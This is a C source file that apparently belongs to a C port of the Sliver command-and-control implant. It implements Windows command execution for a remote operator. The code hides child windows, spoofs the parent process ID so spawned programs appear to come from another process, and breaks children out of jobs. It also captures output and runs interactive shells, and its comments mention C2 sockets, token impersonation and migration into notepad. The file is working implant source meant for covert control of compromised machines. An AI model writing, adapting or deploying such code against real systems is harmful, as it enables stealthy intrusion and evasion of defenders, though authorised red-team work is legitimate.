/* src/platform/win32/exec.c - capture a child process (Win32). */
#if !defined(_WIN32)
#error "src/platform/win32/exec.c must only be compiled for win32 targets"
#endif

#include "sliver/proc.h"
#include "sliver/log.h"

#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#ifndef WIN32_LEAN_AND_MEAN
#define WIN32_LEAN_AND_MEAN
#endif
#include <windows.h>

/* Older SDK headers omit this; the value is stable. */
#ifndef CREATE_NO_WINDOW
#define CREATE_NO_WINDOW 0x08000000u
#endif

#include "sliver/proto.h"

/* Launches a child while inheriting ONLY the three std handles: with
 * bInheritHandles=TRUE and no attribute list the child would also inherit the
 * C2 socket, so a killed implant leaves a live connection behind it. */
static DWORD g_last_error = 0;

unsigned long sliver_child_last_error(void) { return (unsigned long)g_last_error; }

static BOOL spawn_with_std_handles(const char *exe, char *cmdline, HANDLE in, HANDLE out,
                                   HANDLE err, DWORD flags, PROCESS_INFORMATION *pi) {
  STARTUPINFOEXA siex;
  SIZE_T attr_size = 0;
  LPPROC_THREAD_ATTRIBUTE_LIST attrs = NULL;
  HANDLE inherit[3];
  BOOL ok;

  memset(&siex, 0, sizeof(siex));
  siex.StartupInfo.cb = sizeof(siex);
  siex.StartupInfo.dwFlags = STARTF_USESTDHANDLES | STARTF_USESHOWWINDOW;
  /* A release (GUI-subsystem) implant has no console of its own: never let the child pop one. */
  siex.StartupInfo.wShowWindow = SW_HIDE;
  siex.StartupInfo.hStdInput = in;
  siex.StartupInfo.hStdOutput = out;
  siex.StartupInfo.hStdError = err;

  inherit[0] = in;
  inherit[1] = out;
  inherit[2] = err;

  (void)InitializeProcThreadAttributeList(NULL, 1, 0, &attr_size);
  attrs = (LPPROC_THREAD_ATTRIBUTE_LIST)malloc(attr_size == 0 ? 1 : attr_size);
  if (attrs != NULL &&
      InitializeProcThreadAttributeList(attrs, 1, 0, &attr_size) &&
      UpdateProcThreadAttribute(attrs, 0, PROC_THREAD_ATTRIBUTE_HANDLE_LIST, inherit,
                                sizeof(inherit), NULL, NULL)) {
    siex.lpAttributeList = attrs;
    ok = CreateProcessA(exe, cmdline, NULL, NULL, TRUE,
                        flags | CREATE_NO_WINDOW | EXTENDED_STARTUPINFO_PRESENT, NULL, NULL,
                        &siex.StartupInfo, pi);
  } else {
    /* Fall back to plain inheritance rather than failing the request. */
    siex.StartupInfo.cb = sizeof(STARTUPINFOA);
    ok = CreateProcessA(exe, cmdline, NULL, NULL, TRUE, flags | CREATE_NO_WINDOW, NULL, NULL,
                        &siex.StartupInfo, pi);
  }
  if (attrs != NULL) {
    DeleteProcThreadAttributeList(attrs);
    free(attrs);
  }
  if (!ok) {
    g_last_error = GetLastError();
  }
  return ok;
}

/* Captured output is capped: a huge child (dir /s, read-hive style dumps) used to
 * grow the buffer without bound and take the implant down when the RPC payload
 * could not be framed (8 MiB limit). */
#define SLIVER_EXEC_CAPTURE_LIMIT (1024u * 1024u)

static int capture_append(sliver_buf_t *out, const char *buf, DWORD got) {
  if (out->len >= SLIVER_EXEC_CAPTURE_LIMIT) {
    return 0;
  }
  if (out->len + got > SLIVER_EXEC_CAPTURE_LIMIT) {
    got = (DWORD)(SLIVER_EXEC_CAPTURE_LIMIT - out->len);
  }
  return sliver_buf_append(out, buf, got);
}

static void drain(HANDLE h, sliver_buf_t *out) {
  char buf[4096];
  DWORD got = 0;
  while (ReadFile(h, buf, sizeof(buf), &got, NULL) && got > 0) {
    if (capture_append(out, buf, got) != 0) {
      break;
    }
  }
}

/* Reads whatever is already buffered without blocking. */
static void drain_available(HANDLE h, sliver_buf_t *out) {
  char buf[4096];
  for (;;) {
    DWORD avail = 0;
    DWORD got = 0;
    if (!PeekNamedPipe(h, NULL, 0, NULL, &avail, NULL) || avail == 0) {
      return;
    }
    if (!ReadFile(h, buf, sizeof(buf), &got, NULL) || got == 0) {
      return;
    }
    if (capture_append(out, buf, got) != 0) {
      return;
    }
  }
}

/* CreateProcess does not search PATH reliably for a bare name: resolve it first
 * so `execute -o cmd /c ...` works like it does in the Go implant. */
void sliver_resolve_exe(const char *path, char *out, size_t cap) {
  char found[MAX_PATH];
  DWORD n;

  size_t i;
  if (path == NULL) {
    out[0] = '\0';
    return;
  }
  /* CreateProcess takes lpApplicationName verbatim: a forward-slash path fails
   * with ERROR_FILE_NOT_FOUND. The console also eats backslashes in unquoted
   * arguments, so operators naturally type "C:/Windows/.../x.exe" - normalise it
   * instead of rejecting the request. */
  (void)snprintf(out, cap, "%s", path);
  for (i = 0; out[i] != '\0' && i < cap; ++i) {
    if (out[i] == '/') {
      out[i] = '\\';
    }
  }
  if (strchr(path, '\\') != NULL || strchr(path, '/') != NULL) {
    return;
  }
  n = SearchPathA(NULL, path, ".exe", MAX_PATH, found, NULL);
  if (n > 0 && n < MAX_PATH) {
    (void)snprintf(out, cap, "%s", found);
  }
}

/* 0 on success, -1 when the argument does not fit. The previous version ignored
 * snprintf's return, so a long argv produced a truncated command line: the implant then
 * ran a different command than the operator asked for, reported success, and nothing in
 * the logs said otherwise. */
static int append_quoted(char *dst, size_t cap, size_t *offset, const char *arg) {
  int need_quotes = (arg == NULL) || (arg[0] == '\0') || (strpbrk(arg, " \t") != NULL);
  size_t left = *offset < cap ? cap - *offset : 0;
  int n;

  if (left == 0) {
    return -1;
  }
  n = need_quotes ? snprintf(dst + *offset, left, "\"%s\"", arg != NULL ? arg : "")
                  : snprintf(dst + *offset, left, "%s", arg);
  if (n < 0 || (size_t)n >= left) {
    return -1;
  }
  *offset += (size_t)n;
  return 0;
}

int sliver_build_cmdline(char *out, size_t cap, const char *path, const char *const *args,
                         size_t argc) {
  size_t offset = 0;
  size_t i;

  if (out == NULL || cap == 0 || path == NULL) {
    return -1;
  }
  out[0] = '\0';
  if (append_quoted(out, cap, &offset, path) != 0) {
    return -1;
  }
  for (i = 0; i < argc; ++i) {
    size_t left = offset < cap ? cap - offset : 0;
    int n;
    if (left <= 1) {
      return -1;
    }
    n = snprintf(out + offset, left, " ");
    if (n <= 0 || (size_t)n >= left) {
      return -1;
    }
    offset += (size_t)n;
    if (append_quoted(out, cap, &offset, args[i]) != 0) {
      return -1;
    }
  }
  return 0;
}

/* Builds a Windows environment block (K=V\0...\0\0) that inherits the parent
 * environment and applies the requested overrides, mirroring the Go implant's
 * `append(os.Environ(), req.Env...)`. Returns NULL when env_count == 0 (inherit). */
char *sliver_build_env_block(const sliver_exec_env_t *env, size_t env_count, int env_inherit) {
  char *block;
  size_t cap;
  size_t used = 0;
  const char *parent;

  if (env_count == 0) {
    return NULL;
  }
  cap = 32u * 1024u;
  block = (char *)malloc(cap);
  if (block == NULL) {
    return NULL;
  }
  block[0] = '\0';

  parent = env_inherit ? (const char *)GetEnvironmentStringsA() : NULL;
  if (parent != NULL) {
    const char *p = parent;
    while (*p != '\0') {
      size_t len = strlen(p);
      const char *eq = strchr(p, '=');
      size_t key_len = eq != NULL ? (size_t)(eq - p) : len;
      int skip = 0;
      for (size_t i = 0; i < env_count; ++i) {
        if (strlen(env[i].key) == key_len && strncmp(p, env[i].key, key_len) == 0) {
          skip = 1;
          break;
        }
      }
      if (!skip && used + len + 1 < cap) {
        memcpy(block + used, p, len + 1);
        used += len + 1;
      }
      p += len + 1;
    }
    (void)FreeEnvironmentStringsA((LPCH)parent);
  }

  for (size_t i = 0; i < env_count; ++i) {
    int n = snprintf(block + used, cap - used, "%s=%s", env[i].key, env[i].value);
    /* Additive test: with used == cap-1 the old `cap - used - 2` underflowed to
     * SIZE_MAX, so the check always passed and `used += n + 1` ran past the block. */
    if (n < 0 || (size_t)n + 2 > cap - used) {
      break;
    }
    used += (size_t)n + 1;
  }
  block[used] = '\0'; /* double-NUL terminator */
  return block;
}

/* Plain global: __declspec(thread) put a TLS directory into the PE, which a Donut/manually mapped
 * image cannot initialise (migrate = Donut(C implant exe); notepad died). ssh is rare and serialised
 * by its own flow, so a process-wide flag is enough. */
static int g_stdin_pipe = 0;
void sliver_proc_stdin_pipe(int on) { g_stdin_pipe = on; }

int sliver_proc_exec(const char *path, const char *const *args, size_t argc, int capture,
                     sliver_buf_t *out, sliver_buf_t *err, uint32_t *pid_out,
                     uint32_t *status_out, uint32_t ppid,
                     const sliver_exec_env_t *env, size_t env_count, int env_inherit) {
  SECURITY_ATTRIBUTES sa;
  STARTUPINFOEXA si;
  PROCESS_INFORMATION pi;
  LPPROC_THREAD_ATTRIBUTE_LIST attr = NULL;
  HANDLE h_parent = NULL;
  HANDLE nul_in = NULL; /* spoofed children get NUL std handles (see below) */
  HANDLE nul_out = NULL;
  HANDLE out_r = NULL, out_w = NULL, err_r = NULL, err_w = NULL;
  HANDLE in_r = NULL, in_w = NULL;
  char cmdline[8192];
  char *env_block = NULL;
  size_t offset = 0;
  DWORD exit_code = 0;
  DWORD create_flags = 0;

  if (path == NULL) {
    return -1;
  }
  memset(&sa, 0, sizeof(sa));
  sa.nLength = sizeof(sa);
  sa.bInheritHandle = TRUE;
  memset(&si, 0, sizeof(si));
  si.StartupInfo.cb = sizeof(si);
  memset(&pi, 0, sizeof(pi));

  si.StartupInfo.dwFlags = STARTF_USESTDHANDLES | STARTF_USESHOWWINDOW;
  /* Hide the console window a console child (ssh.exe, ...) would otherwise pop from a GUI-subsystem
   * implant. CREATE_NO_WINDOW is not usable here: with no console, OpenSSH's console probe fails
   * ('GetConsoleMode on STD_INPUT_HANDLE failed with 6'). */
  si.StartupInfo.wShowWindow = SW_HIDE;
  /* After make-token the process runs as another user (possibly in another
   * session), where the inherited std handles can be NULL/invalid; handing those
   * to CreateProcess with STARTF_USESTDHANDLES crashes the caller. Fall back to
   * a NUL device so the child always gets valid handles. */
  si.StartupInfo.hStdInput = GetStdHandle(STD_INPUT_HANDLE);
  si.StartupInfo.hStdOutput = GetStdHandle(STD_OUTPUT_HANDLE);
  si.StartupInfo.hStdError = GetStdHandle(STD_ERROR_HANDLE);
  if (g_stdin_pipe && CreatePipe(&in_r, &in_w, &sa, 0)) {
    /* Win32-OpenSSH fails its console probe on a NUL stdin ('GetConsoleMode on STD_INPUT_HANDLE
     * failed with 6': PowerShell/Win32-OpenSSH #856, #1470, OpenSSH bug 2965). A pipe whose write
     * end we close right after CreateProcess gives the child an immediate EOF, like '< empty-file'. */
    (void)SetHandleInformation(in_w, HANDLE_FLAG_INHERIT, 0);
    si.StartupInfo.hStdInput = in_r;
  } else {
    /* The child must never read the implant's stdin: `execute -o cmd.exe` (no arguments) waited
     * for console input and the RPC hit its deadline. Go leaves cmd.Stdin nil, so the child sees
     * the null device - do the same, whatever the inherited handle looks like. */
    HANDLE nul = CreateFileA("NUL", GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE, &sa,
                             OPEN_EXISTING, 0, NULL);
    if (nul != INVALID_HANDLE_VALUE) {
      if (nul_in != NULL && nul_in != INVALID_HANDLE_VALUE) {
        (void)CloseHandle(nul_in);
      }
      nul_in = nul;
      si.StartupInfo.hStdInput = nul;
    } else if (capture && (si.StartupInfo.hStdInput == NULL ||
                           si.StartupInfo.hStdInput == INVALID_HANDLE_VALUE)) {
      si.StartupInfo.hStdInput = NULL;
    }
  }
  if (capture) {
    if (!CreatePipe(&out_r, &out_w, &sa, 0) || !SetHandleInformation(out_r, HANDLE_FLAG_INHERIT, 0)) {
      return -1;
    }
    if (!CreatePipe(&err_r, &err_w, &sa, 0) || !SetHandleInformation(err_r, HANDLE_FLAG_INHERIT, 0)) {
      (void)CloseHandle(out_r);
      (void)CloseHandle(out_w);
      return -1;
    }
    si.StartupInfo.hStdOutput = out_w;
    si.StartupInfo.hStdError = err_w;
  }

  /* Pin the child to a specific parent process (PROC_THREAD_ATTRIBUTE_PARENT_PROCESS)
   * when the operator asked for one.
   *
   * Two things used to make this silently useless:
   *  - an OpenProcess failure fell back to "spawn with the real parent" without a
   *    word, so the operator saw a normal child and assumed the flag worked;
   *  - the child inherited the caller's std handles, and a re-parented child that
   *    cannot use them dies with 0xC0000142 (STATUS_DLL_INIT_FAILED).
   * Both are handled below: a parent-handle failure is reported, and a spoofed
   * child gets NUL std handles (except the capture pipes, which it owns). */
  if (ppid != 0) {
    SIZE_T size = 0;
    h_parent = OpenProcess(PROCESS_CREATE_PROCESS | PROCESS_QUERY_INFORMATION, FALSE,
                           (DWORD)ppid);
    if (h_parent == NULL) {
      LOG_WARN("exec: cannot open parent pid %u for spoofing (win32 %lu), spawning normally",
               (unsigned)ppid, (unsigned long)GetLastError());
    } else {
      (void)InitializeProcThreadAttributeList(NULL, 1, 0, &size);
      attr = (LPPROC_THREAD_ATTRIBUTE_LIST)HeapAlloc(GetProcessHeap(), 0, size);
      if (attr != NULL &&
          InitializeProcThreadAttributeList(attr, 1, 0, &size) &&
          UpdateProcThreadAttribute(attr, 0, PROC_THREAD_ATTRIBUTE_PARENT_PROCESS,
                                    &h_parent, sizeof(h_parent), NULL, NULL)) {
        create_flags |= EXTENDED_STARTUPINFO_PRESENT;
        si.lpAttributeList = attr;
        nul_in = CreateFileA("NUL", GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE, &sa,
                             OPEN_EXISTING, 0, NULL);
        if (nul_in != INVALID_HANDLE_VALUE) {
          si.StartupInfo.hStdInput = nul_in;
        }
        if (!capture) {
          nul_out = CreateFileA("NUL", GENERIC_WRITE, FILE_SHARE_READ | FILE_SHARE_WRITE, &sa,
                                OPEN_EXISTING, 0, NULL);
          if (nul_out != INVALID_HANDLE_VALUE) {
            si.StartupInfo.hStdOutput = nul_out;
            si.StartupInfo.hStdError = nul_out;
          }
        }
        LOG_DEBUG("exec: spoofing parent pid %u (attribute set)", (unsigned)ppid);
      } else if (attr != NULL) {
        HeapFree(GetProcessHeap(), 0, attr);
        attr = NULL;
      }
    }
  }

  /* Quote only the arguments that need it: quoting a switch such as /c breaks
   * cmd.exe parsing (`cmd.exe "/c" "echo hi"`). */
  if (sliver_build_cmdline(cmdline, sizeof(cmdline), path, args, argc) != 0) {
    /* Refuse instead of running a truncated command line. Clean up exactly like the
     * CreateProcess failure path below does. */
    LOG_WARN("exec: command line too long (%u args), refusing to run a truncated one",
             (unsigned)argc);
    if (capture) {
      (void)CloseHandle(out_r);
      (void)CloseHandle(out_w);
      (void)CloseHandle(err_r);
      (void)CloseHandle(err_w);
    }
    if (nul_in != NULL && nul_in != INVALID_HANDLE_VALUE) {
      (void)CloseHandle(nul_in);
    }
    if (nul_out != NULL && nul_out != INVALID_HANDLE_VALUE) {
      (void)CloseHandle(nul_out);
    }
    return -1;
  }
  {
    char resolved[MAX_PATH * 2];
    sliver_resolve_exe(path, resolved, sizeof(resolved));
    env_block = sliver_build_env_block(env, env_count, env_inherit);
    BOOL created = CreateProcessA(resolved, cmdline, NULL, NULL, TRUE, create_flags, env_block,
                                  NULL, &si.StartupInfo, &pi);
    if (!created && (create_flags & EXTENDED_STARTUPINFO_PRESENT) != 0) {
      /* A re-parented child that sits inside a job dies with 0xC0000142 unless it
       * breaks away; not every job allows that, so retry once with the flag and
       * fall through to the normal error path when it is refused. */
      created = CreateProcessA(resolved, cmdline, NULL, NULL, TRUE,
                               create_flags | CREATE_BREAKAWAY_FROM_JOB, env_block, NULL,
                               &si.StartupInfo, &pi);
      if (created) {
        LOG_DEBUG("exec: spawned with CREATE_BREAKAWAY_FROM_JOB");
      }
    }
    if (in_w != NULL) {
      (void)CloseHandle(in_w); /* EOF for the child's stdin */
      in_w = NULL;
    }
    if (in_r != NULL) {
      (void)CloseHandle(in_r); /* the child owns its inherited copy */
      in_r = NULL;
    }
    if (!created) {
      g_last_error = GetLastError();
      LOG_WARN("exec: CreateProcess(%s) failed (win32 %lu, ppid %u)", resolved,
               (unsigned long)g_last_error, (unsigned)ppid);
      free(env_block);
      env_block = NULL;
      if (attr != NULL) {
        (void)DeleteProcThreadAttributeList(attr);
        /* HeapAlloc'd above: DeleteProcThreadAttributeList only releases the OS-side
         * bookkeeping, so the block itself leaked on every failed --ppid execute. */
        (void)HeapFree(GetProcessHeap(), 0, attr);
        attr = NULL;
      }
      if (h_parent != NULL) {
        (void)CloseHandle(h_parent);
      }
      if (capture) {
        (void)CloseHandle(out_r);
        (void)CloseHandle(out_w);
        (void)CloseHandle(err_r);
        (void)CloseHandle(err_w);
      }
      if (nul_in != NULL && nul_in != INVALID_HANDLE_VALUE) {
        (void)CloseHandle(nul_in);
      }
      if (nul_out != NULL && nul_out != INVALID_HANDLE_VALUE) {
        (void)CloseHandle(nul_out);
      }
      return -1;
    }
  }
  if (attr != NULL) {
    (void)DeleteProcThreadAttributeList(attr);
    /* Also free the block: the success path leaked one attribute list per spoofed
     * execute, which is invisible until the implant has run for a while. */
    (void)HeapFree(GetProcessHeap(), 0, attr);
    attr = NULL;
  }
  if (h_parent != NULL) {
    (void)CloseHandle(h_parent);
  }
  free(env_block);
  env_block = NULL;
  if (capture) {
    (void)CloseHandle(out_w);
    (void)CloseHandle(err_w);
  }
  /* Drain while waiting: waiting first would let the child block on a full pipe
   * (64 KiB) and produce truncated output / a leftover process. */
  {
    DWORD deadline = GetTickCount() + 60000;
    for (;;) {
      DWORD wait;
      if (capture) {
        drain_available(out_r, out);
        drain_available(err_r, err);
      }
      wait = WaitForSingleObject(pi.hProcess, 20);
      if (wait == WAIT_OBJECT_0) {
        break;
      }
      if (GetTickCount() > deadline) {
        (void)TerminateProcess(pi.hProcess, 1);
        (void)WaitForSingleObject(pi.hProcess, 5000);
        break;
      }
    }
  }
  if (capture) {
    drain(out_r, out);
    drain(err_r, err);
    (void)CloseHandle(out_r);
    (void)CloseHandle(err_r);
  }
  (void)GetExitCodeProcess(pi.hProcess, &exit_code);
  if (pid_out != NULL) {
    *pid_out = (uint32_t)pi.dwProcessId;
  }
  if (status_out != NULL) {
    *status_out = (uint32_t)exit_code;
  }
  (void)CloseHandle(pi.hThread);
  (void)CloseHandle(pi.hProcess);
  if (nul_in != NULL && nul_in != INVALID_HANDLE_VALUE) {
    (void)CloseHandle(nul_in);
  }
  if (nul_out != NULL && nul_out != INVALID_HANDLE_VALUE) {
    (void)CloseHandle(nul_out);
  }
  return 0;
}


/* --- interactive child ------------------------------------------------- */
struct sliver_child {
  HANDLE stdin_w;
  HANDLE stdout_r;
  HANDLE proc;
  HANDLE thread;
};

int sliver_child_spawn(const char *path, const char *const *args, size_t argc,
                       sliver_child_t **out, uint32_t *pid_out) {
  SECURITY_ATTRIBUTES sa;
  STARTUPINFOA si;
  PROCESS_INFORMATION pi;
  HANDLE in_r = NULL, in_w = NULL, out_r = NULL, out_w = NULL;
  sliver_child_t *child;
  char cmdline[8192];
  size_t offset = 0;

  if (path == NULL || out == NULL) {
    return -1;
  }
  memset(&sa, 0, sizeof(sa));
  sa.nLength = sizeof(sa);
  sa.bInheritHandle = TRUE;
  memset(&si, 0, sizeof(si));
  si.cb = sizeof(si);
  memset(&pi, 0, sizeof(pi));

  if (!CreatePipe(&in_r, &in_w, &sa, 0) || !SetHandleInformation(in_w, HANDLE_FLAG_INHERIT, 0)) {
    return -1;
  }
  if (!CreatePipe(&out_r, &out_w, &sa, 0) || !SetHandleInformation(out_r, HANDLE_FLAG_INHERIT, 0)) {
    (void)CloseHandle(in_r);
    (void)CloseHandle(in_w);
    return -1;
  }
  si.dwFlags = STARTF_USESTDHANDLES;
  si.hStdInput = in_r;
  si.hStdOutput = out_w;
  si.hStdError = out_w;

  if (sliver_build_cmdline(cmdline, sizeof(cmdline), path, args, argc) != 0) {
    /* Refuse instead of running a truncated command line; child_spawn owns exactly
     * these four pipe handles, so mirror its CreateProcess failure path. */
    LOG_WARN("exec: command line too long (%u args), refusing to run a truncated one",
             (unsigned)argc);
    (void)CloseHandle(in_r);
    (void)CloseHandle(in_w);
    (void)CloseHandle(out_r);
    (void)CloseHandle(out_w);
    return -1;
  }
  {
    char resolved[MAX_PATH * 2];
    sliver_resolve_exe(path, resolved, sizeof(resolved));
    /* The shell path: without this, cmd.exe/powershell.exe flashes a window on the desktop. */
    si.dwFlags |= STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    if (!CreateProcessA(resolved, cmdline, NULL, NULL, TRUE,
                        CREATE_NEW_PROCESS_GROUP | CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
    g_last_error = GetLastError();
      (void)CloseHandle(in_r);
      (void)CloseHandle(in_w);
      (void)CloseHandle(out_r);
      (void)CloseHandle(out_w);
      return -1;
    }
  }
  (void)CloseHandle(in_r);
  (void)CloseHandle(out_w);

  child = (sliver_child_t *)calloc(1, sizeof(*child));
  if (child == NULL) {
    (void)TerminateProcess(pi.hProcess, 1);
    (void)CloseHandle(pi.hProcess);
    (void)CloseHandle(pi.hThread);
    (void)CloseHandle(in_w);
    (void)CloseHandle(out_r);
    return -1;
  }
  child->stdin_w = in_w;
  child->stdout_r = out_r;
  child->proc = pi.hProcess;
  child->thread = pi.hThread;
  *out = child;
  if (pid_out != NULL) {
    *pid_out = (uint32_t)pi.dwProcessId;
  }
  return 0;
}

long sliver_child_write(sliver_child_t *c, const void *buf, size_t len) {
  DWORD written = 0;
  if (c == NULL || c->stdin_w == NULL) {
    return -1;
  }
  if (!WriteFile(c->stdin_w, buf, (DWORD)len, &written, NULL)) {
    return -1;
  }
  return (long)written;
}

long sliver_child_read(sliver_child_t *c, void *buf, size_t len) {
  DWORD got = 0;
  if (c == NULL || c->stdout_r == NULL) {
    return -1;
  }
  if (!ReadFile(c->stdout_r, buf, (DWORD)len, &got, NULL)) {
    return 0;
  }
  return (long)got;
}

void sliver_child_close_stdin(sliver_child_t *c) {
  HANDLE h;
  if (c == NULL) {
    return;
  }
  /* The session thread (tunnel close/data) and the shell reader thread both
   * call this: exchange first so the handle is closed exactly once. */
  h = (HANDLE)InterlockedExchangePointer((PVOID volatile *)&c->stdin_w, NULL);
  if (h != NULL) {
    (void)CloseHandle(h);
  }
}

int sliver_child_wait(sliver_child_t *c, uint32_t *status_out) {
  DWORD code = 0;
  if (c == NULL || c->proc == NULL) {
    return -1;
  }
  (void)WaitForSingleObject(c->proc, 60000);
  (void)GetExitCodeProcess(c->proc, &code);
  if (status_out != NULL) {
    *status_out = (uint32_t)code;
  }
  return 0;
}

void sliver_child_terminate(sliver_child_t *c) {
  if (c != NULL && c->proc != NULL) {
    (void)TerminateProcess(c->proc, 1);
  }
}

void sliver_child_free(sliver_child_t *c) {
  if (c == NULL) {
    return;
  }
  sliver_child_close_stdin(c);
  if (c->stdout_r != NULL) {
    (void)CloseHandle(c->stdout_r);
  }
  if (c->thread != NULL) {
    (void)CloseHandle(c->thread);
  }
  if (c->proc != NULL) {
    (void)CloseHandle(c->proc);
  }
  free(c);
}













/* Starts a child with NUL stdio and returns its pid, leaving it running.
 *
 * The background branch of `execute` used sliver_child_spawn() and then freed the child at once.
 * Freeing it closes the read end of the pipes the child inherited, so the child's first write to
 * stdout/stderr failed with ERROR_NO_DATA and most children (cmd.exe included) exited immediately:
 * the operator got a pid for a process that was already gone, and `ps` never listed it. A
 * background child must not share the implant's pipes at all. */
int sliver_child_spawn_detached(const char *path, const char *const *args, size_t argc,
                                uint32_t *pid_out) {
  STARTUPINFOA si;
  PROCESS_INFORMATION pi;
  SECURITY_ATTRIBUTES sa;
  HANDLE nul_in = INVALID_HANDLE_VALUE;
  HANDLE nul_out = INVALID_HANDLE_VALUE;
  char cmdline[8192];
  char resolved[MAX_PATH * 2];
  BOOL ok;

  if (path == NULL || pid_out == NULL) {
    return -1;
  }
  if (sliver_build_cmdline(cmdline, sizeof(cmdline), path, args, argc) != 0) {
    LOG_WARN("exec: command line too long (%u args), refusing to run a truncated one",
             (unsigned)argc);
    return -1;
  }
  sliver_resolve_exe(path, resolved, sizeof(resolved));
  memset(&sa, 0, sizeof(sa));
  sa.nLength = sizeof(sa);
  sa.bInheritHandle = TRUE;
  nul_in = CreateFileA("NUL", GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE, &sa, OPEN_EXISTING,
                       0, NULL);
  nul_out = CreateFileA("NUL", GENERIC_WRITE, FILE_SHARE_READ | FILE_SHARE_WRITE, &sa,
                        OPEN_EXISTING, 0, NULL);
  if (nul_in == INVALID_HANDLE_VALUE || nul_out == INVALID_HANDLE_VALUE) {
    if (nul_in != INVALID_HANDLE_VALUE) {
      (void)CloseHandle(nul_in);
    }
    if (nul_out != INVALID_HANDLE_VALUE) {
      (void)CloseHandle(nul_out);
    }
    return -1;
  }
  memset(&si, 0, sizeof(si));
  si.cb = sizeof(si);
  si.dwFlags = STARTF_USESTDHANDLES;
  si.hStdInput = nul_in;
  si.hStdOutput = nul_out;
  si.hStdError = nul_out;
  memset(&pi, 0, sizeof(pi));
  ok = CreateProcessA(resolved[0] != '\0' ? resolved : path, cmdline, NULL, NULL, TRUE,
                      CREATE_NO_WINDOW | CREATE_NEW_PROCESS_GROUP, NULL, NULL, &si, &pi);
  {
    DWORD last = GetLastError();
    (void)CloseHandle(nul_in);
    (void)CloseHandle(nul_out);
    if (!ok) {
      LOG_WARN("exec: background CreateProcess(%s) failed (%lu)",
               resolved[0] != '\0' ? resolved : path, (unsigned long)last);
      return -1;
    }
  }
  *pid_out = (uint32_t)pi.dwProcessId;
  (void)CloseHandle(pi.hThread);
  (void)CloseHandle(pi.hProcess);
  return 0;
}
